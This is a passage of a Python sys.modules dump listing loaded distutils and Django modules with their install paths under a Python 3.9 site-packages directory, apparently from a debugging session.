 'distutils._modified': <module 'distutils._modified' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/_modified.py'>,
 'distutils.archive_util': <module 'distutils.archive_util' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/archive_util.py'>,
 'distutils.cmd': <module 'distutils.cmd' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/cmd.py'>,
 'distutils.command': <module 'distutils.command' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/command/__init__.py'>,
 'distutils.command.bdist': <module 'distutils.command.bdist' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/command/bdist.py'>,
 'distutils.compat': <module 'distutils.compat' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/compat/__init__.py'>,
 'distutils.compat.py39': <module 'distutils.compat.py39' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/compat/py39.py'>,
 'distutils.compilers': <module 'distutils.compilers' (namespace)>,
 'distutils.compilers.C': <module 'distutils.compilers.C' (namespace)>,
 'distutils.compilers.C.errors': <module 'distutils.compilers.C.errors' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/compilers/C/errors.py'>,
 'distutils.core': <module 'distutils.core' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/core.py'>,
 'distutils.debug': <module 'distutils.debug' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/debug.py'>,
 'distutils.dir_util': <module 'distutils.dir_util' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/dir_util.py'>,
 'distutils.dist': <module 'distutils.dist' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/dist.py'>,
 'distutils.errors': <module 'distutils.errors' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/errors.py'>,
 'distutils.extension': <module 'distutils.extension' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/extension.py'>,
 'distutils.fancy_getopt': <module 'distutils.fancy_getopt' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/fancy_getopt.py'>,
 'distutils.file_util': <module 'distutils.file_util' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/file_util.py'>,
 'distutils.filelist': <module 'distutils.filelist' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/filelist.py'>,
 'distutils.log': <module 'distutils.log' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/log.py'>,
 'distutils.spawn': <module 'distutils.spawn' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/spawn.py'>,
 'distutils.util': <module 'distutils.util' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/util.py'>,
 'distutils.version': <module 'distutils.version' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/version.py'>,
 'django': <module 'django' from '/usr/local/lib/python3.9/site-packages/django/__init__.py'>,
 'django.apps': <module 'django.apps' from '/usr/local/lib/python3.9/site-packages/django/apps/__init__.py'>,
 'django.apps.config': <module 'django.apps.config' from '/usr/local/lib/python3.9/site-packages/django/apps/config.py'>,
 'django.apps.registry': <module 'django.apps.registry' from '/usr/local/lib/python3.9/site-packages/django/apps/registry.py'>,
 'django.conf': <module 'django.conf' from '/usr/local/lib/python3.9/site-packages/django/conf/__init__.py'>,
 'django.conf.global_settings': <module 'django.conf.global_settings' from '/usr/local/lib/python3.9/site-packages/django/conf/global_settings.py'>,
 'django.conf.locale': <module 'django.conf.locale' from '/usr/local/lib/python3.9/site-packages/django/conf/locale/__init__.py'>,
 'django.conf.locale.en': <module 'django.conf.locale.en' from '/usr/local/lib/python3.9/site-packages/django/conf/locale/en/__init__.py'>,
 'django.conf.locale.en.formats': <module 'django.conf.locale.en.formats' from '/usr/local/lib/python3.9/site-packages/django/conf/locale/en/formats.py'>,
 'django.conf.urls': <module 'django.conf.urls' from '/usr/local/lib/python3.9/site-packages/django/conf/urls/__init__.py'>,
 'django.contrib': <module 'django.contrib' from '/usr/local/lib/python3.9/site-packages/django/contrib/__init__.py'>,
 'django.contrib.admin': <module 'django.contrib.admin' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/__init__.py'>,
 'django.contrib.admin.actions': <module 'django.contrib.admin.actions' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/actions.py'>,
 'django.contrib.admin.apps': <module 'django.contrib.admin.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/apps.py'>,
 'django.contrib.admin.checks': <module 'django.contrib.admin.checks' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/checks.py'>,
 'django.contrib.admin.decorators': <module 'django.contrib.admin.decorators' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/decorators.py'>,
 'django.contrib.admin.exceptions': <module 'django.contrib.admin.exceptions' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/exceptions.py'>,
 'django.contrib.admin.filters': <module 'django.contrib.admin.filters' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/filters.py'>,
 'django.contrib.admin.helpers': <module 'django.contrib.admin.helpers' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/helpers.py'>,
 'django.contrib.admin.migrations': <module 'django.contrib.admin.migrations' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/migrations/__init__.py'>,
 'django.contrib.admin.migrations.0001_initial': <module 'django.contrib.admin.migrations.0001_initial' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/migrations/0001_initial.py'>,
 'django.contrib.admin.migrations.0002_logentry_remove_auto_add': <module 'django.contrib.admin.migrations.0002_logentry_remove_auto_add' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/migrations/0002_logentry_remove_auto_add.py'>,
 'django.contrib.admin.migrations.0003_logentry_add_action_flag_choices': <module 'django.contrib.admin.migrations.0003_logentry_add_action_flag_choices' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/migrations/0003_logentry_add_action_flag_choices.py'>,
 'django.contrib.admin.models': <module 'django.contrib.admin.models' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/models.py'>,
 'django.contrib.admin.options': <module 'django.contrib.admin.options' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/options.py'>,
 'django.contrib.admin.sites': <module 'django.contrib.admin.sites' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/sites.py'>,
 'django.contrib.admin.templatetags': <module 'django.contrib.admin.templatetags' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/__init__.py'>,
 'django.contrib.admin.templatetags.admin_list': <module 'django.contrib.admin.templatetags.admin_list' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/admin_list.py'>,
 'django.contrib.admin.templatetags.admin_modify': <module 'django.contrib.admin.templatetags.admin_modify' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/admin_modify.py'>,
 'django.contrib.admin.templatetags.admin_urls': <module 'django.contrib.admin.templatetags.admin_urls' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/admin_urls.py'>,
 'django.contrib.admin.templatetags.base': <module 'django.contrib.admin.templatetags.base' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/base.py'>,
 'django.contrib.admin.templatetags.log': <module 'django.contrib.admin.templatetags.log' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/templatetags/log.py'>,
 'django.contrib.admin.utils': <module 'django.contrib.admin.utils' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/utils.py'>,
 'django.contrib.admin.views': <module 'django.contrib.admin.views' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/views/__init__.py'>,
 'django.contrib.admin.views.autocomplete': <module 'django.contrib.admin.views.autocomplete' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/views/autocomplete.py'>,
 'django.contrib.admin.views.main': <module 'django.contrib.admin.views.main' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/views/main.py'>,
 'django.contrib.admin.widgets': <module 'django.contrib.admin.widgets' from '/usr/local/lib/python3.9/site-packages/django/contrib/admin/widgets.py'>,
 'django.contrib.auth': <module 'django.contrib.auth' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/__init__.py'>,
 'django.contrib.auth.admin': <module 'django.contrib.auth.admin' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/admin.py'>,
 'django.contrib.auth.apps': <module 'django.contrib.auth.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/apps.py'>,
 'django.contrib.auth.backends': <module 'django.contrib.auth.backends' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/backends.py'>,
 'django.contrib.auth.base_user': <module 'django.contrib.auth.base_user' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/base_user.py'>,
 'django.contrib.auth.checks': <module 'django.contrib.auth.checks' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/checks.py'>,
 'django.contrib.auth.context_processors': <module 'django.contrib.auth.context_processors' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/context_processors.py'>,
 'django.contrib.auth.forms': <module 'django.contrib.auth.forms' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/forms.py'>,
 'django.contrib.auth.hashers': <module 'django.contrib.auth.hashers' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/hashers.py'>,
 'django.contrib.auth.management': <module 'django.contrib.auth.management' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/management/__init__.py'>,
 'django.contrib.auth.middleware': <module 'django.contrib.auth.middleware' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/middleware.py'>,
 'django.contrib.auth.migrations': <module 'django.contrib.auth.migrations' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/__init__.py'>,
 'django.contrib.auth.migrations.0001_initial': <module 'django.contrib.auth.migrations.0001_initial' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0001_initial.py'>,
 'django.contrib.auth.migrations.0002_alter_permission_name_max_length': <module 'django.contrib.auth.migrations.0002_alter_permission_name_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0002_alter_permission_name_max_length.py'>,
 'django.contrib.auth.migrations.0003_alter_user_email_max_length': <module 'django.contrib.auth.migrations.0003_alter_user_email_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0003_alter_user_email_max_length.py'>,
 'django.contrib.auth.migrations.0004_alter_user_username_opts': <module 'django.contrib.auth.migrations.0004_alter_user_username_opts' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0004_alter_user_username_opts.py'>,
 'django.contrib.auth.migrations.0005_alter_user_last_login_null': <module 'django.contrib.auth.migrations.0005_alter_user_last_login_null' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0005_alter_user_last_login_null.py'>,
 'django.contrib.auth.migrations.0006_require_contenttypes_0002': <module 'django.contrib.auth.migrations.0006_require_contenttypes_0002' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0006_require_contenttypes_0002.py'>,
 'django.contrib.auth.migrations.0007_alter_validators_add_error_messages': <module 'django.contrib.auth.migrations.0007_alter_validators_add_error_messages' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0007_alter_validators_add_error_messages.py'>,
 'django.contrib.auth.migrations.0008_alter_user_username_max_length': <module 'django.contrib.auth.migrations.0008_alter_user_username_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0008_alter_user_username_max_length.py'>,
 'django.contrib.auth.migrations.0009_alter_user_last_name_max_length': <module 'django.contrib.auth.migrations.0009_alter_user_last_name_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0009_alter_user_last_name_max_length.py'>,
 'django.contrib.auth.migrations.0010_alter_group_name_max_length': <module 'django.contrib.auth.migrations.0010_alter_group_name_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0010_alter_group_name_max_length.py'>,
 'django.contrib.auth.migrations.0011_update_proxy_permissions': <module 'django.contrib.auth.migrations.0011_update_proxy_permissions' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0011_update_proxy_permissions.py'>,
 'django.contrib.auth.migrations.0012_alter_user_first_name_max_length': <module 'django.contrib.auth.migrations.0012_alter_user_first_name_max_length' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/migrations/0012_alter_user_first_name_max_length.py'>,
 'django.contrib.auth.models': <module 'django.contrib.auth.models' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/models.py'>,
 'django.contrib.auth.password_validation': <module 'django.contrib.auth.password_validation' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/password_validation.py'>,
 'django.contrib.auth.signals': <module 'django.contrib.auth.signals' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/signals.py'>,
 'django.contrib.auth.tokens': <module 'django.contrib.auth.tokens' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/tokens.py'>,
 'django.contrib.auth.validators': <module 'django.contrib.auth.validators' from '/usr/local/lib/python3.9/site-packages/django/contrib/auth/validators.py'>,
 'django.contrib.contenttypes': <module 'django.contrib.contenttypes' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/__init__.py'>,
 'django.contrib.contenttypes.admin': <module 'django.contrib.contenttypes.admin' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/admin.py'>,
 'django.contrib.contenttypes.apps': <module 'django.contrib.contenttypes.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/apps.py'>,
 'django.contrib.contenttypes.checks': <module 'django.contrib.contenttypes.checks' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/checks.py'>,
 'django.contrib.contenttypes.fields': <module 'django.contrib.contenttypes.fields' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/fields.py'>,
 'django.contrib.contenttypes.forms': <module 'django.contrib.contenttypes.forms' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/forms.py'>,
 'django.contrib.contenttypes.management': <module 'django.contrib.contenttypes.management' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/management/__init__.py'>,
 'django.contrib.contenttypes.migrations': <module 'django.contrib.contenttypes.migrations' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/migrations/__init__.py'>,
 'django.contrib.contenttypes.migrations.0001_initial': <module 'django.contrib.contenttypes.migrations.0001_initial' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/migrations/0001_initial.py'>,
 'django.contrib.contenttypes.migrations.0002_remove_content_type_name': <module 'django.contrib.contenttypes.migrations.0002_remove_content_type_name' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/migrations/0002_remove_content_type_name.py'>,
 'django.contrib.contenttypes.models': <module 'django.contrib.contenttypes.models' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/models.py'>,
 'django.contrib.contenttypes.views': <module 'django.contrib.contenttypes.views' from '/usr/local/lib/python3.9/site-packages/django/contrib/contenttypes/views.py'>,
 'django.contrib.messages': <module 'django.contrib.messages' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/__init__.py'>,
 'django.contrib.messages.api': <module 'django.contrib.messages.api' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/api.py'>,
 'django.contrib.messages.apps': <module 'django.contrib.messages.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/apps.py'>,
 'django.contrib.messages.constants': <module 'django.contrib.messages.constants' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/constants.py'>,
 'django.contrib.messages.context_processors': <module 'django.contrib.messages.context_processors' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/context_processors.py'>,
 'django.contrib.messages.middleware': <module 'django.contrib.messages.middleware' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/middleware.py'>,
 'django.contrib.messages.storage': <module 'django.contrib.messages.storage' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/storage/__init__.py'>,
 'django.contrib.messages.storage.base': <module 'django.contrib.messages.storage.base' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/storage/base.py'>,
 'django.contrib.messages.storage.cookie': <module 'django.contrib.messages.storage.cookie' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/storage/cookie.py'>,
 'django.contrib.messages.storage.fallback': <module 'django.contrib.messages.storage.fallback' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/storage/fallback.py'>,
 'django.contrib.messages.storage.session': <module 'django.contrib.messages.storage.session' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/storage/session.py'>,
 'django.contrib.messages.utils': <module 'django.contrib.messages.utils' from '/usr/local/lib/python3.9/site-packages/django/contrib/messages/utils.py'>,
 'django.contrib.sessions': <module 'django.contrib.sessions' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/__init__.py'>,
 'django.contrib.sessions.apps': <module 'django.contrib.sessions.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/apps.py'>,
 'django.contrib.sessions.backends': <module 'django.contrib.sessions.backends' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/backends/__init__.py'>,
 'django.contrib.sessions.backends.base': <module 'django.contrib.sessions.backends.base' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/backends/base.py'>,
 'django.contrib.sessions.backends.db': <module 'django.contrib.sessions.backends.db' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/backends/db.py'>,
 'django.contrib.sessions.base_session': <module 'django.contrib.sessions.base_session' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/base_session.py'>,
 'django.contrib.sessions.exceptions': <module 'django.contrib.sessions.exceptions' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/exceptions.py'>,
 'django.contrib.sessions.middleware': <module 'django.contrib.sessions.middleware' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/middleware.py'>,
 'django.contrib.sessions.migrations': <module 'django.contrib.sessions.migrations' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/migrations/__init__.py'>,
 'django.contrib.sessions.migrations.0001_initial': <module 'django.contrib.sessions.migrations.0001_initial' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/migrations/0001_initial.py'>,
 'django.contrib.sessions.models': <module 'django.contrib.sessions.models' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/models.py'>,
 'django.contrib.sessions.serializers': <module 'django.contrib.sessions.serializers' from '/usr/local/lib/python3.9/site-packages/django/contrib/sessions/serializers.py'>,
 'django.contrib.sites': <module 'django.contrib.sites' from '/usr/local/lib/python3.9/site-packages/django/contrib/sites/__init__.py'>,
 'django.contrib.sites.shortcuts': <module 'django.contrib.sites.shortcuts' from '/usr/local/lib/python3.9/site-packages/django/contrib/sites/shortcuts.py'>,
 'django.contrib.staticfiles': <module 'django.contrib.staticfiles' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/__init__.py'>,
 'django.contrib.staticfiles.apps': <module 'django.contrib.staticfiles.apps' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/apps.py'>,
 'django.contrib.staticfiles.checks': <module 'django.contrib.staticfiles.checks' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/checks.py'>,
 'django.contrib.staticfiles.finders': <module 'django.contrib.staticfiles.finders' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/finders.py'>,
 'django.contrib.staticfiles.handlers': <module 'django.contrib.staticfiles.handlers' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/handlers.py'>,
 'django.contrib.staticfiles.management': <module 'django.contrib.staticfiles.management' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/management/__init__.py'>,
 'django.contrib.staticfiles.management.commands': <module 'django.contrib.staticfiles.management.commands' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/management/commands/__init__.py'>,
 'django.contrib.staticfiles.management.commands.runserver': <module 'django.contrib.staticfiles.management.commands.runserver' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/management/commands/runserver.py'>,
 'django.contrib.staticfiles.utils': <module 'django.contrib.staticfiles.utils' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/utils.py'>,
 'django.contrib.staticfiles.views': <module 'django.contrib.staticfiles.views' from '/usr/local/lib/python3.9/site-packages/django/contrib/staticfiles/views.py'>,
 'django.core': <module 'django.core' from '/usr/local/lib/python3.9/site-packages/django/core/__init__.py'>,
 'django.core.cache': <module 'django.core.cache' from '/usr/local/lib/python3.9/site-packages/django/core/cache/__init__.py'>,
 'django.core.cache.backends': <module 'django.core.cache.backends' from '/usr/local/lib/python3.9/site-packages/django/core/cache/backends/__init__.py'>,
 'django.core.cache.backends.base': <module 'django.core.cache.backends.base' from '/usr/local/lib/python3.9/site-packages/django/core/cache/backends/base.py'>,
 'django.core.cache.backends.filebased': <module 'django.core.cache.backends.filebased' from '/usr/local/lib/python3.9/site-packages/django/core/cache/backends/filebased.py'>,
 'django.core.cache.backends.locmem': <module 'django.core.cache.backends.locmem' from '/usr/local/lib/python3.9/site-packages/django/core/cache/backends/locmem.py'>,
 'django.core.cache.utils': <module 'django.core.cache.utils' from '/usr/local/lib/python3.9/site-packages/django/core/cache/utils.py'>,
 'django.core.checks': <module 'django.core.checks' from '/usr/local/lib/python3.9/site-packages/django/core/checks/__init__.py'>,
 'django.core.checks.async_checks': <module 'django.core.checks.async_checks' from '/usr/local/lib/python3.9/site-packages/django/core/checks/async_checks.py'>,
 'django.core.checks.caches': <module 'django.core.checks.caches' from '/usr/local/lib/python3.9/site-packages/django/core/checks/caches.py'>,
 'django.core.checks.database': <module 'django.core.checks.database' from '/usr/local/lib/python3.9/site-packages/django/core/checks/database.py'>,
 'django.core.checks.messages': <module 'django.core.checks.messages' from '/usr/local/lib/python3.9/site-packages/django/core/checks/messages.py'>,
 'django.core.checks.model_checks': <module 'django.core.checks.model_checks' from '/usr/local/lib/python3.9/site-packages/django/core/checks/model_checks.py'>,
 'django.core.checks.registry': <module 'django.core.checks.registry' from '/usr/local/lib/python3.9/site-packages/django/core/checks/registry.py'>,
 'django.core.checks.security': <module 'django.core.checks.security' from '/usr/local/lib/python3.9/site-packages/django/core/checks/security/__init__.py'>,
 'django.core.checks.security.base': <module 'django.core.checks.security.base' from '/usr/local/lib/python3.9/site-packages/django/core/checks/security/base.py'>,
 'django.core.checks.security.csrf': <module 'django.core.checks.security.csrf' from '/usr/local/lib/python3.9/site-packages/django/core/checks/security/csrf.py'>,
 'django.core.checks.security.sessions': <module 'django.core.checks.security.sessions' from '/usr/local/lib/python3.9/site-packages/django/core/checks/security/sessions.py'>,
 'django.core.checks.templates': <module 'django.core.checks.templates' from '/usr/local/lib/python3.9/site-packages/django/core/checks/templates.py'>,
 'django.core.checks.translation': <module 'django.core.checks.translation' from '/usr/local/lib/python3.9/site-packages/django/core/checks/translation.py'>,
 'django.core.checks.urls': <module 'django.core.checks.urls' from '/usr/local/lib/python3.9/site-packages/django/core/checks/urls.py'>,
 'django.core.exceptions': <module 'django.core.exceptions' from '/usr/local/lib/python3.9/site-packages/django/core/exceptions.py'>,
 'django.core.files': <module 'django.core.files' from '/usr/local/lib/python3.9/site-packages/django/core/files/__init__.py'>,
 'django.core.files.base': <module 'django.core.files.base' from '/usr/local/lib/python3.9/site-packages/django/core/files/base.py'>,
 'django.core.files.images': <module 'django.core.files.images' from '/usr/local/lib/python3.9/site-packages/django/core/files/images.py'>,
 'django.core.files.locks': <module 'django.core.files.locks' from '/usr/local/lib/python3.9/site-packages/django/core/files/locks.py'>,
 'django.core.files.move': <module 'django.core.files.move' from '/usr/local/lib/python3.9/site-packages/django/core/files/move.py'>,
 'django.core.files.storage': <module 'django.core.files.storage' from '/usr/local/lib/python3.9/site-packages/django/core/files/storage.py'>,
 'django.core.files.temp': <module 'django.core.files.temp' from '/usr/local/lib/python3.9/site-packages/django/core/files/temp.py'>,
 'django.core.files.uploadedfile': <module 'django.core.files.uploadedfile' from '/usr/local/lib/python3.9/site-packages/django/core/files/uploadedfile.py'>,
 'django.core.files.uploadhandler': <module 'django.core.files.uploadhandler' from '/usr/local/lib/python3.9/site-packages/django/core/files/uploadhandler.py'>,
 'django.core.files.utils': <module 'django.core.files.utils' from '/usr/local/lib/python3.9/site-packages/django/core/files/utils.py'>,
 'django.core.handlers': <module 'django.core.handlers' from '/usr/local/lib/python3.9/site-packages/django/core/handlers/__init__.py'>,
 'django.core.handlers.asgi': <module 'django.core.handlers.asgi' from '/usr/local/lib/python3.9/site-packages/django/core/handlers/asgi.py'>,
 'django.core.handlers.base': <module 'django.core.handlers.base' from '/usr/local/lib/python3.9/site-packages/django/core/handlers/base.py'>,
 'django.core.handlers.exception': <module 'django.core.handlers.exception' from '/usr/local/lib/python3.9/site-packages/django/core/handlers/exception.py'>,
 'django.core.handlers.wsgi': <module 'django.core.handlers.wsgi' from '/usr/local/lib/python3.9/site-packages/django/core/handlers/wsgi.py'>,
 'django.core.mail': <module 'django.core.mail' from '/usr/local/lib/python3.9/site-packages/django/core/mail/__init__.py'>,
 'django.core.mail.message': <module 'django.core.mail.message' from '/usr/local/lib/python3.9/site-packages/django/core/mail/message.py'>,
 'django.core.mail.utils': <module 'django.core.mail.utils' from '/usr/local/lib/python3.9/site-packages/django/core/mail/utils.py'>,
 'django.core.management': <module 'django.core.management' from '/usr/local/lib/python3.9/site-packages/django/core/management/__init__.py'>,
 'django.core.management.base': <module 'django.core.management.base' from '/usr/local/lib/python3.9/site-packages/django/core/management/base.py'>,
 'django.core.management.color': <module 'django.core.management.color' from '/usr/local/lib/python3.9/site-packages/django/core/management/color.py'>,
 'django.core.management.commands': <module 'django.core.management.commands' from '/usr/local/lib/python3.9/site-packages/django/core/management/commands/__init__.py'>,
 'django.core.management.commands.runserver': <module 'django.core.management.commands.runserver' from '/usr/local/lib/python3.9/site-packages/django/core/management/commands/runserver.py'>,
 'django.core.paginator': <module 'django.core.paginator' from '/usr/local/lib/python3.9/site-packages/django/core/paginator.py'>,
 'django.core.serializers': <module 'django.core.serializers' from '/usr/local/lib/python3.9/site-packages/django/core/serializers/__init__.py'>,
 'django.core.serializers.base': <module 'django.core.serializers.base' from '/usr/local/lib/python3.9/site-packages/django/core/serializers/base.py'>,
 'django.core.serializers.json': <module 'django.core.serializers.json' from '/usr/local/lib/python3.9/site-packages/django/core/serializers/json.py'>,
 'django.core.serializers.python': <module 'django.core.serializers.python' from '/usr/local/lib/python3.9/site-packages/django/core/serializers/python.py'>,
 'django.core.servers': <module 'django.core.servers' from '/usr/local/lib/python3.9/site-packages/django/core/servers/__init__.py'>,
 'django.core.servers.basehttp': <module 'django.core.servers.basehttp' from '/usr/local/lib/python3.9/site-packages/django/core/servers/basehttp.py'>,
 'django.core.signals': <module 'django.core.signals' from '/usr/local/lib/python3.9/site-packages/django/core/signals.py'>,
 'django.core.signing': <module 'django.core.signing' from '/usr/local/lib/python3.9/site-packages/django/core/signing.py'>,
 'django.core.validators': <module 'django.core.validators' from '/usr/local/lib/python3.9/site-packages/django/core/validators.py'>,
 'django.core.wsgi': <module 'django.core.wsgi' from '/usr/local/lib/python3.9/site-packages/django/core/wsgi.py'>,
 'django.db': <module 'django.db' from '/usr/local/lib/python3.9/site-packages/django/db/__init__.py'>,
 'django.db.backends': <module 'django.db.backends' from '/usr/local/lib/python3.9/site-packages/django/db/backends/__init__.py'>,
 'django.db.backends.base': <module 'django.db.backends.base' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/__init__.py'>,
 'django.db.backends.base.base': <module 'django.db.backends.base.base' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/base.py'>,
 'django.db.backends.base.client': <module 'django.db.backends.base.client' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/client.py'>,
 'django.db.backends.base.creation': <module 'django.db.backends.base.creation' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/creation.py'>,
 'django.db.backends.base.features': <module 'django.db.backends.base.features' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/features.py'>,
 'django.db.backends.base.introspection': <module 'django.db.backends.base.introspection' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/introspection.py'>,
 'django.db.backends.base.operations': <module 'django.db.backends.base.operations' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/operations.py'>,
 'django.db.backends.base.schema': <module 'django.db.backends.base.schema' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/schema.py'>,
 'django.db.backends.base.validation': <module 'django.db.backends.base.validation' from '/usr/local/lib/python3.9/site-packages/django/db/backends/base/validation.py'>,
 'django.db.backends.ddl_references': <module 'django.db.backends.ddl_references' from '/usr/local/lib/python3.9/site-packages/django/db/backends/ddl_references.py'>,
 'django.db.backends.signals': <module 'django.db.backends.signals' from '/usr/local/lib/python3.9/site-packages/django/db/backends/signals.py'>,
 'django.db.backends.sqlite3': <module 'django.db.backends.sqlite3' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/__init__.py'>,
 'django.db.backends.sqlite3.base': <module 'django.db.backends.sqlite3.base' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/base.py'>,
 'django.db.backends.sqlite3.client': <module 'django.db.backends.sqlite3.client' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/client.py'>,
 'django.db.backends.sqlite3.creation': <module 'django.db.backends.sqlite3.creation' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/creation.py'>,
 'django.db.backends.sqlite3.features': <module 'django.db.backends.sqlite3.features' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/features.py'>,
 'django.db.backends.sqlite3.introspection': <module 'django.db.backends.sqlite3.introspection' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/introspection.py'>,
